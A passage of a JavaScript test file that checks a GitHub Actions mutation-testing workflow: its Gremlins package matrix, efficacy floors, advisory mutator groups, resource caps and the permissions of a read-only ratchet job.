// SPDX-License-Identifier: MIT

import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";

const ROOT = path.resolve(import.meta.dirname, "..");
const workflow = fs.readFileSync(
  path.join(ROOT, ".github/workflows/quality-mutation-monthly.yml"),
  "utf8",
);
const GATE = path.join(ROOT, "scripts/ci/mutation-gate.sh");

// internal/sandbox used to sit here with the generator and the integration
// tree, because its launcher only proves anything on a Landlock kernel and the
// enforcement tests re-exec the test binary. MUT-SANDBOX moved it into the
// matrix at the most permissive floor (0/0) so a scoped dispatch can measure it
// on Linux CI; the floors ratchet after that first run.
const excludedProductionDirs = new Set(["internal/banner/gen", "internal/integration"]);
// PW-6.8: the 6 mutator types Gremlins disables by default. They are measured
// by the advisory job and must stay out of the gating matrix, whose floors were
// all measured without them.
const advisoryFlags = [
  "--invert-logical",
  "--invert-bitwise",
  "--invert-bwassign",
  "--invert-assignments",
  "--invert-loopctrl",
  "--remove-self-assignments",
];
// The 5 mutators Gremlins enables by default. The gating matrix already
// measures these, so the advisory job explicitly disables all 5 rather than
// re-running them alongside the 6 above.
const defaultMutatorFlags = [
  "--arithmetic-base=false",
  "--conditionals-boundary=false",
  "--conditionals-negation=false",
  "--increment-decrement=false",
  "--invert-negatives=false",
];
// The advisory job splits the gating matrix's packages across these groups so
// each leg stays well under the runner's measured CPU-shutdown ceiling.
// scripts/mutation-config.test.mjs is the only place this partition is
// written down; the workflow's own matrix.include is checked against it.
const advisoryGroupPackages = new Map([
  ["server", ["./internal/server"]],
  ["edge", ["./internal/edge"]],
  ["generic", ["./internal/generic"]],
  [
    "misc-a",
    [
      "./internal/adapter",
      "./internal/adapter/drydock",
      "./internal/auth",
      "./internal/audit",
      "./internal/ops",
    ],
  ],
  ["misc-b", ["./internal/docker", "./internal/mcp", "./internal/metrics"]],
  ["docker-compose", ["./internal/docker"]],
  ["docker-compose-txn", ["./internal/docker"]],
  ["docker-compose-runtime", ["./internal/docker"]],
  [
    "misc-c",
    [
      "./cmd/portwing",
      "./internal/banner",
      "./internal/config",
      "./internal/log",
      "./internal/pool",
      "./internal/protocol",
    ],
  ],
  ["sandbox", ["./internal/sandbox"]],
]);
// PW-6.8: the leg-wide efficacy floor for each advisory group's 6 extra
// mutators, measured in run 33901506579 (2026-09-04) and set to
// floor(measured) - 2pp of slack. See the matrix.include `floor:` field and
// the ADVISORY_GROUP_FLOORS env block above for the per-leg comments; this
// map is the single source both are checked against.
const advisoryGroupFloors = new Map([
  ["server", 93],
  ["edge", 80],
  ["generic", 81],
  ["misc-a", 92],
  ["misc-b", 92],
  ["docker-compose", 0],
  ["docker-compose-txn", 0],
  ["docker-compose-runtime", 0],
  ["misc-c", 90],
  ["sandbox", 0],
]);
const timeoutCoefficients = new Set(["pool", "protocol"]);
// adapter-drydock needs the coefficient in its advisory row (run 33848880338:
// 30 of 32 extra mutants TIMED OUT under the default coefficient) without
// touching the gated matrix, whose floor for adapter-drydock hasn't been
// remeasured under a coefficient yet. This set only widens the advisory-side
// check below; timeoutCoefficients above stays the gating-matrix contract.
// config joined it after run 46324624017: 160 ms coverage gather, 74 of 74
// advisory mutants TIMED OUT.
const advisoryTimeoutCoefficients = new Set([...timeoutCoefficients, "adapter-drydock", "config"]);
// ./internal/docker is measured in four legs that split its files with
// Gremlins' --exclude-files (scripts/ci/mutation-exclude-files.sh), because the
// compose stack's mutants took longer than the 120 minute job timeout in one
// leg (run 48967838968). The docker leg keeps the floors the whole package had.
// docker-compose's floors are what run 49140069713 measured less 1.0 point.
// docker-compose-txn and docker-compose-runtime both keep the floors the one
// leg that held their files had, until a run measures them apart.
// Keyed by leg name, since the package is shared.
const DOCKER_PACKAGE = "./internal/docker";
const dockerLegs = new Map([
  ["docker", { floors: [93.48, 93.68], timeoutMinutes: "120", timeoutCoefficient: undefined }],
  ["docker-compose", { floors: [93.74, 94.28], timeoutMinutes: "120", timeoutCoefficient: "5" }],
  [
    "docker-compose-txn",
    { floors: [94.73, 95.59], timeoutMinutes: "120", timeoutCoefficient: "5" },
  ],
  [
    "docker-compose-runtime",
    { floors: [94.73, 95.59], timeoutMinutes: "120", timeoutCoefficient: "5" },
  ],
]);
// The advisory rows for the compose legs carry the same coefficient.
const advisoryDockerCoefficients = new Map([
  ["docker-compose", "5"],
  ["docker-compose-txn", "5"],
  ["docker-compose-runtime", "5"],
]);
// The compose legs get their own advisory group and job budget.
const advisoryDockerGroupTimeouts = new Map([
  ["misc-b", "45"],
  ["docker-compose", "90"],
  ["docker-compose-txn", "90"],
  ["docker-compose-runtime", "90"],
]);
// A package's identity in the matrices: its path, except for the docker legs,
// which share one and are told apart by name.
function legKey(packagePath, name) {
  return packagePath === DOCKER_PACKAGE ? name : packagePath;
}
const expectedFloors = new Map([
  ["./cmd/portwing", [100, 100]],
  ["./internal/server", [84.74, 96.37]],
  ["./internal/adapter", [93.78, 93.28]],
  ["./internal/adapter/drydock", [85.71, 94.49]],
  ["./internal/audit", [93.67, 100]],
  ["./internal/auth", [91.77, 97.96]],
  ["./internal/banner", [76.92, 99.0]],
  ["./internal/config", [97.75, 100]],
  ["./internal/edge", [85.54, 91]],
  ["./internal/generic", [99, 100]],
  ["./internal/log", [100, 100]],
  ["./internal/mcp", [93.78, 87.97]],
  ["./internal/metrics", [90, 83.04]],
  // Inherited from internal/audit, not measured on the split package.
  ["./internal/ops", [93.67, 100]],
  ["./internal/pool", [50, 80]],
  ["./internal/protocol", [100, 100]],
  ["./internal/sandbox", [90, 82]],
]);

function productionPackagePaths() {
  const packages = [];
  function visit(relativeDir) {
    const absoluteDir = path.join(ROOT, relativeDir);
    const entries = fs.readdirSync(absoluteDir, { withFileTypes: true });
    const hasProductionGo = entries.some(
      (entry) => entry.isFile() && entry.name.endsWith(".go") && !entry.name.endsWith("_test.go"),
    );
    if (hasProductionGo && !excludedProductionDirs.has(relativeDir)) packages.push(relativeDir);
    for (const entry of entries) {
      if (entry.isDirectory()) visit(path.join(relativeDir, entry.name));
    }
  }
  for (const root of ["cmd", "internal"]) visit(root);
  return packages.sort();
}

function matrixEntries(source) {
  const start = source.indexOf("      matrix:\n");
  const end = source.indexOf("\n    steps:", start);
  assert.notEqual(start, -1, "mutation matrix is missing");
  assert.notEqual(end, -1, "mutation steps are missing");
  return source
    .slice(start, end)
    .split("\n          - name: ")
    .slice(1)
    .map((entry) => {
      const lines = entry.split("\n");
      const fields = {};
      for (const line of lines) {
        const match = line.match(/^ {12}([a-z_]+): (.+)$/u);
        if (match) fields[match[1]] = match[2];
      }
      fields.name = lines[0];
      return fields;
    });
}

function assertMutationWorkflow(source, expectedPackages = productionPackagePaths()) {
  const entries = matrixEntries(source);
  // The docker legs share a package, so it is checked once here and the legs
  // are checked against dockerLegs below. Every other package appears once.
  const dockerEntries = entries.filter((entry) => entry.package === DOCKER_PACKAGE);
  if (
    JSON.stringify(dockerEntries.map((entry) => entry.name).sort()) !==
    JSON.stringify([...dockerLegs.keys()].sort())
  ) {
    throw new Error("the docker package must be measured by exactly its documented legs");
  }
  const actualPackages = entries
    .filter((entry) => entry.package !== DOCKER_PACKAGE)
    .map((entry) => entry.package)
    .concat(dockerEntries.length > 0 ? [DOCKER_PACKAGE] : [])
    .sort();
  const expectedPackagePaths = expectedPackages.map((packagePath) => `./${packagePath}`).sort();
  if (JSON.stringify(actualPackages) !== JSON.stringify(expectedPackagePaths)) {
    throw new Error("every real production package must appear exactly once");
  }
  for (const entry of entries) {
    const dockerLeg = dockerLegs.get(entry.name);
    const expectedName = entry.package.replace(/^\.\/(?:cmd|internal)\//u, "").replaceAll("/", "-");
    if (entry.package === DOCKER_PACKAGE) {
      assert.ok(dockerLeg, `unexpected docker leg ${entry.name}`);
      if (entry.timeout_minutes !== dockerLeg.timeoutMinutes) {
        throw new Error(`${entry.name} job budget`);
      }
      if (entry.timeout_coefficient !== dockerLeg.timeoutCoefficient) {
        throw new Error(`${entry.name} timeout coefficient`);
      }
    } else {
      assert.equal(entry.name, expectedName);
      assert.ok(expectedFloors.has(entry.package), `unexpected mutation package ${entry.package}`);
    }
    const expectedFloor =
      entry.package === DOCKER_PACKAGE ? dockerLeg.floors : expectedFloors.get(entry.package);
    if (entry.zero_mutants === "true") {
      assert.equal(
        expectedFloor,
        null,
        "a package with measured floors cannot use the zero-mutant exception",
      );
      assert.equal(entry.efficacy, undefined);
      assert.equal(entry.mcover, undefined);
    } else {
      assert.notEqual(expectedFloor, null);
      for (const field of ["efficacy", "mcover"]) {
        assert.match(
          entry[field] ?? "",
          /^(?:\d+)(?:\.\d+)?$/u,
          `${entry.name} is missing ${field}`,
        );
        assert.ok(Number(entry[field]) >= 0 && Number(entry[field]) <= 100);
      }
      if (Number(entry.efficacy) !== expectedFloor[0]) {
        throw new Error(`${entry.name} efficacy floor is weakened`);
      }
      if (Number(entry.mcover) !== expectedFloor[1]) {
        throw new Error(`${entry.name} mcover floor is weakened`);
      }
    }
    if (entry.name === "metrics") assert.equal(entry.workers, "1");
    // Gremlins budgets each mutant at the coverage-gathering time times the
    // coefficient. Both of these packages measure well under a second, so the
    // default of 3 timed their mutants out and scored them 0.00/0.00 while
    // verifying nothing. See PW-6.2.
    if (timeoutCoefficients.has(entry.name) && entry.timeout_coefficient !== "40") {
      throw new Error(`${entry.name} needs its timeout coefficient`);
    }
  }

  assert.doesNotMatch(source, /^ {4}continue-on-error:/mu, "mutation failures must block the job");
  const runStep = mutationRunStep(source);
  assert.doesNotMatch(
    runStep,
    /^ {8}continue-on-error:/mu,
    "Gremlins failures must not be ignored at step level",
  );
  assert.match(
    runStep,
    /set -euo pipefail/u,
    "the report pipeline must preserve Gremlins failures",
  );
  assert.match(
    runStep,
    /^ {10}if \[ "\$\{\{ matrix\.zero_mutants \|\| false \}\}" = "true" \]; then$/mu,
    "Gremlins script must preserve the zero-mutant branch",
  );
  assert.match(
    runStep,
    /^ {12}gremlins unleash --tags="" \\\n+^ {14}"\$\{gremlins_args\[@\]\+"\$\{gremlins_args\[@\]\}"\}" \\\n+^ {14}--output mutation-report\.json \\\n+^ {14}"\$\{\{ matrix\.package \}\}" 2>&1 \| tee mutation-report\.txt$/mu,
    "Gremlins executable unleash command is malformed",
  );
  // The floors are only real because mutation-gate.sh reads the report and
  // exits non-zero. It has to be the next command in the same step, on its
  // own, so nothing can swallow its status. See PW-6.1.
  assert.match(
    runStep,
    /^ {12}\.\/scripts\/ci\/mutation-gate\.sh mutation-report\.json "\$\{\{ matrix\.efficacy \}\}" "\$\{\{ matrix\.mcover \}\}"$/mu,
    "the mutation floors must be enforced by scripts/ci/mutation-gate.sh",
  );
  // Gremlins' own threshold flags parse and then do nothing: Viper returns a
  // bound float64 pflag as a string, so report.assess() reads 0 and never
  // fires. Anything that reintroduces them is claiming a gate that is not
  // there. See the header of scripts/ci/mutation-gate.sh.
  assert.doesNotMatch(
    runStep,
    /--threshold-(?:efficacy|mcover)/u,
    "Gremlins' own threshold flags are inert and must not be trusted",
  );
  assert.doesNotMatch(
    runStep,
    /^ {10}if false; then$/mu,
    "Gremlins script must preserve the zero-mutant branch",
  );
  assert.match(runStep, /gremlins_args\+=\(--workers "\$\{\{ matrix\.workers \}\}"\)/u);
  assert.match(
    runStep,
    /gremlins_args\+=\(--timeout-coefficient "\$\{\{ matrix\.timeout_coefficient \}\}"\)/u,
  );
  // The docker legs share a package and are told apart by this script. Without
  // the exclusion each would mutate the whole package and time out together.
  assert.match(
    runStep,
    /^ {14}docker_excludes="\$\(scripts\/ci\/mutation-exclude-files\.sh "\$\{\{ matrix\.name \}\}"\)"\n^ {14}gremlins_args\+=\(--exclude-files "\$\{docker_excludes\}"\)$/mu,
    "the docker legs must scope themselves with scripts/ci/mutation-exclude-files.sh",
  );
  assert.match(runStep, /\| tee mutation-report\.txt/u);
  assert.match(runStep, /grep -q "No results to report" mutation-report\.txt/u);
  assert.match(source, /name: Upload mutation report/u);
  assert.match(source, /^ {12}mutation-report\.txt$/mu);
  assert.match(source, /^ {12}mutation-report\.json$/mu);
  assert.match(source, /internal\/banner\/gen is generator-only/u);
  assert.match(source, /internal\/integration is integration-test-only/u);
  assertCanaryJob(source);
  assertAdvisoryJob(source, entries);
  assertAdvisorySummaryJob(source);
  assertMutationSurvivorsRecordStep(source, entries);
  assertRatchetJob(source);
  assertScopedDispatch(source, entries);
}

// Comment lines are not code, the same reasoning
// scripts/quality-history-config-test.sh:52 applies to its own bash
// equivalent: a "must not contain X" assertion that reads through comments
// would fail the moment a comment mentions X in passing, such as this job's
// own header explaining why it never runs git push.
function stripComments(text) {
  return text
    .split("\n")
    .filter((line) => !/^\s*#/u.test(line))
    .join("\n");
}

// The `run: |` step bodies only, not the whole job block. Every job in this
// file pins actions with a version comment (`# v7.0.1`) and every job runs on
// `ubuntu-24.04`, both of which contain a decimal-looking substring that has
// nothing to do with a ratchet parameter. Scoping to the executable bodies is
// what makes "no floating-point literal" a check on the ratchet's own numbers
// (min gain, buffer floor, seed buffers) rather than a check that breaks on
// the runner image tag.
function runStepBodies(jobText) {
  const lines = jobText.split("\n");
  const bodies = [];
  let collecting = false;
  let bodyLines = [];
  let bodyIndent = null;
  for (const line of lines) {
    if (/^ {8}run: \|$/u.test(line)) {
      if (collecting) bodies.push(bodyLines.join("\n"));
      collecting = true;
      bodyLines = [];
      bodyIndent = null;
      continue;
    }
    if (collecting) {
      if (line.trim() === "") {
        bodyLines.push(line);
        continue;
      }
      const indentMatch = line.match(/^( +)/u);
      const indent = indentMatch ? indentMatch[1].length : 0;
      if (bodyIndent === null) bodyIndent = indent;
      if (indent < bodyIndent) {
        bodies.push(bodyLines.join("\n"));
        collecting = false;
        bodyLines = [];
        bodyIndent = null;
      } else {
        bodyLines.push(line);
      }
    }
  }
  if (collecting) bodies.push(bodyLines.join("\n"));
  return bodies.join("\n---\n");
}

// Locates a step by its exact `- name: ` line within a job's text and
// returns the step's ENTIRE block -- the `- name:` line itself through
// every key that follows it (env:, run:, if:, continue-on-error:, shell:,
// working-directory:, whatever it has) -- as an array of literal lines,
// indentation included. Pinning only the run: scalar left every OTHER key
// on the step unchecked: `if: false`, `continue-on-error: true`, or a
// `shell:` override that changes how the same script text even runs all
// pass with an identical body. The step name must occur exactly once in
// the job text first: `indexOf` finding the first match silently accepts a
// same-named decoy step placed earlier with `if: false` and the real body,
// shadowing whichever step actually runs. A YAML clipped block scalar
// (`|`, the default chomping) keeps exactly one trailing newline; the blank
// line(s) between this step and whatever text follows in the source are
// formatting, not part of any key's value, so trailing blank entries are
// trimmed.
function stepBlockLines(jobText, stepName, missingMessage) {
  const nameLine = `      - name: ${stepName}`;
  const nameLineRe = new RegExp(`^ {6}- name: ${escapeForRegExp(stepName)}$`, "gmu");
  const matches = [...jobText.matchAll(nameLineRe)];
  assert.notEqual(matches.length, 0, missingMessage);
  assert.ok(
    matches.length === 1,
    `the step named ${JSON.stringify(stepName)} must appear exactly once in the job, found ${matches.length} (a same-named decoy step can shadow the real one)`,
  );
  const stepStart = matches[0].index;
  assert.ok(jobText.slice(stepStart, stepStart + nameLine.length) === nameLine);
  const nextStepMatch = /^ {6}- name: /mu.exec(jobText.slice(stepStart + nameLine.length));
  const stepText =
    nextStepMatch === null
      ? jobText.slice(stepStart)
      : jobText.slice(stepStart, stepStart + nameLine.length + nextStepMatch.index);
  const lines = stepText.split("\n");
  while (lines.length > 0 && lines[lines.length - 1] === "") lines.pop();
  assert.ok(lines.length > 0, `${missingMessage} (empty step block)`);
  return lines;
}

// PW-5.5's split applies here too: the ratchet job reads this run's own
// records and the quality-history series and proposes; it must never hold
// write access and never execute Go, Gremlins or git's write path. Unlike
// `history`, it also has no reason to hold `contents: write`, so its own
// permissions block is asserted at exactly `contents: read` rather than just
// "no write scope".
function assertRatchetJob(source) {
  const ratchet = jobBlock(source, "ratchet", "the mutation ratchet job is missing");

  assert.match(
    ratchet,
    /^ {4}needs: \[gremlins, history\]$/mu,
    "the ratchet job must need both gremlins and history",
  );

  const permissionsMatch = ratchet.match(/^ {4}permissions:\n((?: {6}.+\n)+)/mu);
  assert.ok(permissionsMatch, "the ratchet job must declare its own permissions");
  const permissionsLines = permissionsMatch[1].split("\n").filter((line) => line.length > 0);
  assert.ok(
    permissionsLines.length === 1 && permissionsLines[0] === "      contents: read",
    "the ratchet job's permissions must be exactly contents: read",
  );

  const code = stripComments(ratchet);
  for (const forbidden of ["actions/setup-go", "gremlins unleash", "git push", "git commit"]) {
    assert.doesNotMatch(
      code,
      new RegExp(escapeForRegExp(forbidden), "u"),
      `the ratchet job must not run '${forbidden}'; it only reads`,
    );
  }

  assert.doesNotMatch(
    runStepBodies(ratchet),
    /\d+\.\d+/u,
    "the ratchet job's run steps must not hardcode a floating-point literal; ratchet parameters live in scripts/ci/mutation-ratchet.sh",
  );
}

// PW-6.8: the advisory job exists to measure the mutators the gating matrix
// deliberately leaves off. Two things have to stay true for that split to mean
// anything: the advisory job must never gate, and the gating jobs must never
// pick up the advisory mutators, because every floor in the matrix was measured
// without them.
function assertAdvisoryJob(source, entries) {
  const advisory = jobBlock(source, "mutation-advisory", "the advisory mutator job is missing");
  const runStep = mutationRunStep(source);

  assert.doesNotMatch(
    advisory,
    /mutation-gate\.sh/u,
    "the advisory job must not call the gate, or it stops being advisory",
  );
  for (const flag of advisoryFlags) {
    assert.match(
      advisory,
      new RegExp(`^ {12}${escapeForRegExp(flag)}$`, "mu"),
      `the advisory job must enable ${flag}`,
    );
    assert.doesNotMatch(
      runStep,
      new RegExp(escapeForRegExp(flag), "u"),
      `${flag} would invalidate every floor measured without it`,
    );
  }
  // The 5 default mutators are already measured by the gating matrix, so the
  // advisory job must explicitly disable every one of them rather than
  // re-running all 11: that duplication is what pushed a 4-group split over
  // the runner's CPU ceiling.
  for (const flag of defaultMutatorFlags) {
    assert.match(
      advisory,
      new RegExp(`^ {12}${escapeForRegExp(flag)}$`, "mu"),
      `the advisory job must disable ${flag}`,
    );
  }

  // Declaring advisory_flags is not the same as running with it: a version
  // that keeps the array but drops it from the unleash invocation would still
  // pass every check above while gremlins measured only the 5 default
  // mutators. The invocation must expand both arrays literally.
  assert.match(
    advisory,
    /^ {12}if ! "\$\{resource_cap\[@\]\+"\$\{resource_cap\[@\]\}"\}" gremlins unleash --tags="" \\\n^ {14}"\$\{advisory_flags\[@\]\}" \\\n^ {14}"\$\{default_mutator_flags\[@\]\}" \\\n^ {14}"\$\{coefficient_args\[@\]\+"\$\{coefficient_args\[@\]\}"\}" \\\n^ {14}"\$\{worker_args\[@\]\+"\$\{worker_args\[@\]\}"\}" \\\n^ {14}"\$\{scope_args\[@\]\+"\$\{scope_args\[@\]\}"\}" \\\n^ {14}--output "\$\{report\}" \\\n^ {14}"\$\{package\}" 2>&1 \| tee "mutation-advisory-\$\{name\}\.txt"; then$/mu,
    "the advisory job must expand advisory_flags and default_mutator_flags on the unleash invocation",
  );
  assert.match(
    advisory,
    /^ {16}docker_excludes="\$\(scripts\/ci\/mutation-exclude-files\.sh "\$\{name\}"\)"\n^ {16}scope_args\+=\(--exclude-files "\$\{docker_excludes\}"\)$/mu,
    "the advisory docker legs must scope themselves with scripts/ci/mutation-exclude-files.sh",
  );

  // A runaway mutant (the TIMED OUT INVERT_LOOPCTRL and INVERT_LOGICAL ones in
  // internal/edge) kept running until the runner VM died, in runs 46801505866,
  // 46969231706 and 46983642304. The edge group must run gremlins inside a
  // capped cgroup scope, must refuse to run uncapped if the scope cannot start,
  // and the cap must keep the kernel's OOM kill off the scope as a whole.
  assert.match(
    advisory,
    /MATRIX_MEMORY_MAX_GB: \$\{\{ matrix\.memory_max_gb \}\}/u,
    "the advisory step must read matrix.memory_max_gb",
  );
  assert.match(
    advisory,
    /MATRIX_WORKERS: \$\{\{ matrix\.workers \}\}/u,
    "the advisory step must read matrix.workers",
  );
  for (const fragment of [
    'sudo env "PATH=${PATH}" "HOME=${HOME}" "LC_ALL=C" "GOFLAGS=${GOFLAGS:-}" "PORTWING_CRASH_SIM=${PORTWING_CRASH_SIM:-}"',
    "systemd-run --scope",
    '-p "MemoryMax=${MATRIX_MEMORY_MAX_GB}G"',
    "-p MemorySwapMax=0",
    "-p CPUQuota=300%",
    "-p OOMPolicy=continue",
    '--uid="$(id -u)" --gid="$(id -g)"',
    "refusing to run uncapped",
  ]) {
    assert.ok(advisory.includes(fragment), `the advisory step must carry ${fragment}`);
  }

  // mutationRunStep is checked for step-level continue-on-error above, but
  // that check is scoped to the gating job's own step. continue-on-error on
  // the advisory step would swallow its zero-advisory-mutants exit 1 and
  // report the job green having measured nothing, so it is banned anywhere
  // in this job, not just on one named step.
  assert.doesNotMatch(
    advisory,
    /continue-on-error:/u,
    "continue-on-error must not appear anywhere in the advisory job",
  );

  // A flag Gremlins renamed would be swallowed by the per-package guard and
  // read as an unavailable package, and a run that discovers no advisory
  // mutants at all measured nothing. Both are the PW-6.1 failure, so both have
  // to be loud.
  assert.match(
    advisory,
    /^ {10}help_text="\$\(gremlins unleash --help\)"$/mu,
    "the advisory job must check the flag names against the binary",
  );
  assert.match(
    advisory,
    /^ {10}if \[ "\$\{advisory_mutants\}" -eq 0 \]; then$/mu,
    "the advisory job must fail when the advisory mutators produce nothing",
  );

  // Gremlins v0.6.0's report.Do() exits 0 without writing the JSON file when
  // a package has zero mutants of the requested types (report.go:71-73,
  // 243-249). Without this branch a report-less success reads as
  // "unavailable" instead of "measured zero". The default-mutator floors
  // remain independent of which advisory types produce mutants.
  assert.match(
    advisory,
    /^ {12}if \[ ! -f "\$\{report\}" \]; then$/mu,
    "the advisory job must treat a report-less success as zero mutants, not unavailable",
  );
  const zeroMutantsHeadlineRow = `headline_rows+=("| \\\`${advisoryPackageVar}\\\` | 0 | 0 | 0 | 0 | n/a |")`;
  const zeroMutantsMutatorRow = `mutator_rows+=("| \\\`${advisoryPackageVar}\\\` | 0 | 0 | 0 | 0 | 0 | 0 |")`;
  assert.match(
    advisory,
    new RegExp(`^ {14}${escapeForRegExp(zeroMutantsHeadlineRow)}$`, "mu"),
    "the advisory job's zero-mutants branch must record an explicit zero headline row",
  );
  assert.match(
    advisory,
    new RegExp(`^ {14}${escapeForRegExp(zeroMutantsMutatorRow)}$`, "mu"),
    "the advisory job's zero-mutants branch must record an explicit zero mutator row",
  );

  // Gremlins computes efficacy as killed/(killed+lived); NOT COVERED plays no
  // part in that ratio. A guard that also sums not_covered would let a
  // package that is all NOT COVERED (or all TIMED OUT) fall through with
  // killed+lived+not_covered > 0 and print Gremlins' 0.00 efficacy as a
  // measured value, the same bug scripts/ci/mutation-gate.sh's own guard
  // avoids by summing only killed and lived.
  assert.match(
    advisory,
    new RegExp(`^ {12}${escapeForRegExp(advisoryUnmeasuredGuard)}$`, "mu"),
    "the advisory job's unmeasured guard must sum only killed and lived, not not_covered",
  );
  assert.doesNotMatch(
    advisory,
    new RegExp(escapeForRegExp(killedPlusLivedPlusNotCovered), "u"),
    "the advisory job's unmeasured guard must not include not_covered",
  );

  // The single-job form used to publish straight to GITHUB_STEP_SUMMARY.
  // Splitting it into a matrix means each leg only has one group's worth of
  // rows, so the combined table has to move to mutation-advisory-summary; a
  // leg publishing its own partial table would be four incomplete summaries
  // instead of one.
  assert.doesNotMatch(
    advisory,
    /GITHUB_STEP_SUMMARY/u,
    "each advisory leg must hand its rows to mutation-advisory-summary, not publish a partial table itself",
  );
  assert.match(
    advisory,
    /^ {10}printf '%s\\n' "\$\{headline_rows\[@\]\}" >mutation-advisory-headline\.txt$/mu,
    "the advisory job must write its headline rows for the summary job to collect",
  );
  assert.match(
    advisory,
    /^ {10}printf '%s\\n' "\$\{mutator_rows\[@\]\}" >mutation-advisory-mutators\.txt$/mu,
    "the advisory job must write its mutator rows for the summary job to collect",
  );
  assert.match(
    advisory,
    /^ {10}name: mutation-advisory-\$\{\{ matrix\.group \}\}-\$\{\{ github\.run_id \}\}$/mu,
    "each advisory leg must upload its rows under a group-scoped artifact name",
  );

  assertAdvisoryMatrix(advisory, entries);
}

// The matrix that replaced the single job. Every package the gating matrix
// above measures has to land in exactly one group here, with the same floor
// (or the same blank floor, for a zero_mutants package), or the advisory
// table silently stops covering a package the gating matrix still enforces.
function assertAdvisoryMatrix(advisory, entries) {
  const strategyStart = advisory.indexOf("    strategy:\n");
  const stepsStart = advisory.indexOf("\n    steps:", strategyStart);
  assert.notEqual(strategyStart, -1, "the advisory job must be a matrix of package groups");
  assert.notEqual(stepsStart, -1, "the advisory job's matrix block has no steps boundary");
  const strategy = advisory.slice(strategyStart, stepsStart);

  assert.match(
    strategy,
    /^ {6}fail-fast: false$/mu,
    "the advisory matrix must set fail-fast: false so one group's failure does not hide the rest",
  );
  assert.match(
    strategy,
    /^ {6}matrix:\n {8}include:$/mu,
    "the advisory job must declare a matrix.include list of groups",
  );

  const groupBlocks = strategy.split(/\n {10}- group: /u).slice(1);
  assert.ok(groupBlocks.length > 0, "the advisory matrix must declare at least one group");
  const edgeBlock = groupBlocks.find((block) => block.startsWith("edge\n"));
  assert.ok(
    edgeBlock !== undefined && /^ {12}memory_max_gb: \d+$/mu.test(edgeBlock),
    "the edge advisory group must set memory_max_gb",
  );

  const seenPackages = new Map();
  const groupsFound = new Map();

  for (const block of groupBlocks) {
    const groupName = block.split("\n")[0];
    const marker = "            packages: |\n";
    const packagesStart = block.indexOf(marker);
    assert.notEqual(packagesStart, -1, `advisory group ${groupName} must declare packages: |`);

    // PW-6.8: the leg-wide floor for this group's 6 extra mutators, measured
    // in run 33901506579. It lives in the preamble between the group name
    // and its packages: | marker, alongside whatever comments explain it.
    const preamble = block.slice(0, packagesStart);
    const floorMatch = preamble.match(/^ {12}floor: (\d+)$/mu);
    assert.ok(floorMatch, `${groupName} is missing its advisory floor`);
    if (groupName === "docker-compose") {
      assert.match(
        preamble,
        /^ {12}workers: 2$/mu,
        "the docker-compose advisory group must use two workers",
      );
      assert.match(
        preamble,
        /^ {12}memory_max_gb: 10$/mu,
        "the docker-compose advisory group must use the 10 GB cap and CPU quota",
      );
    }
    const expectedGroupTimeout = advisoryDockerGroupTimeouts.get(groupName);
    if (expectedGroupTimeout !== undefined) {
      assert.match(
        preamble,
        new RegExp(`^ {12}timeout_minutes: ${expectedGroupTimeout}$`, "mu"),
        `${groupName} must set its advisory job budget`,
      );
    }
    const expectedGroupFloor = advisoryGroupFloors.get(groupName);
    assert.ok(expectedGroupFloor !== undefined, `unexpected advisory group ${groupName}`);
    if (Number(floorMatch[1]) !== expectedGroupFloor) {
      throw new Error(`${groupName} advisory floor is weakened`);
    }

    const rest = block.slice(packagesStart + marker.length);

    const packageLines = [];
    for (const line of rest.split("\n")) {
      if (line === "") break;
      assert.ok(
        line.startsWith("              "),
        `advisory group ${groupName} has a malformed package line: ${line}`,
      );
      packageLines.push(line.slice("              ".length));
    }
    assert.ok(packageLines.length > 0, `advisory group ${groupName} lists no packages`);

    const packages = packageLines.map((line) => {
      const parts = line.split("|");
      if (parts.length !== 3 && parts.length !== 4) {
        throw new Error(`advisory group ${groupName} has a malformed entry: ${line}`);
      }
      const [packagePath, name, floor, coefficient = ""] = parts;
      return { packagePath, name, floor, coefficient };
    });
    groupsFound.set(groupName, packages);

    for (const { packagePath, name, floor, coefficient } of packages) {
      const key = legKey(packagePath, name);
      if (seenPackages.has(key)) {
        throw new Error(`${key} appears in both '${seenPackages.get(key)}' and '${groupName}'`);
      }
      seenPackages.set(key, groupName);

      const entry = entries.find(
        (candidate) =>
          candidate.package === packagePath &&
          (packagePath !== DOCKER_PACKAGE || candidate.name === name),
      );
      assert.ok(
        entry,
        `${packagePath} is in advisory group '${groupName}' but not in the gating matrix`,
      );
      if (name !== entry.name) {
        throw new Error(`${packagePath}'s advisory row must use the gating matrix's name`);
      }
      if (entry.zero_mutants === "true") {
        if (floor !== "") {
          throw new Error(
            `${entry.name} has no gating floor and its advisory row must leave one blank`,
          );
        }
      } else if (floor !== entry.efficacy) {
        throw new Error(
          `${entry.name}'s advisory row must carry the efficacy floor the matrix measured`,
        );
      }

      // A package in advisoryTimeoutCoefficients needs the same coefficient
      // in its advisory row: without it the advisory leg re-creates the
      // all-TIMED OUT run that scored 0.00% and read as a real measurement.
      // adapter-drydock is advisory-only here (the gated row has no
      // coefficient), so this checks the advisory group's own row, not the
      // gating matrix.
      const expectedCoefficient = advisoryTimeoutCoefficients.has(name)
        ? "40"
        : (advisoryDockerCoefficients.get(name) ?? "");
      if (coefficient !== expectedCoefficient) {
        throw new Error(
          `${name}'s advisory row must carry the timeout coefficient the advisory group requires`,
        );
      }
    }
  }

  const gatedPackages = entries.map((entry) => legKey(entry.package, entry.name)).sort();
  const advisoryPackagesFound = [...seenPackages.keys()].sort();
  if (JSON.stringify(gatedPackages) !== JSON.stringify(advisoryPackagesFound)) {
    throw new Error("every package in the gating matrix must appear in exactly one advisory group");
  }

  // The specific partition, not just full coverage: server, edge and generic
  // each sized enough (~9, ~5, ~6 gated minutes) to run alone, and the rest
  // spread across two more groups. A future rebalance is fine as long as it
  // is deliberate; this catches a group silently losing or gaining a package.
  const expectedGroupNames = [...advisoryGroupPackages.keys()].sort();
  const actualGroupNames = [...groupsFound.keys()].sort();
  if (JSON.stringify(expectedGroupNames) !== JSON.stringify(actualGroupNames)) {
    throw new Error("the advisory matrix's groups no longer match the documented partition");
  }
  for (const [groupName, expectedPackages] of advisoryGroupPackages) {
    const actualPackages = groupsFound
      .get(groupName)
      .map((entry) => entry.packagePath)
      .sort();
    if (JSON.stringify([...expectedPackages].sort()) !== JSON.stringify(actualPackages)) {
      throw new Error(
        `advisory group '${groupName}' no longer matches its documented package list`,
      );
    }
  }
}

// The single job this used to be would silently swallow the runner's
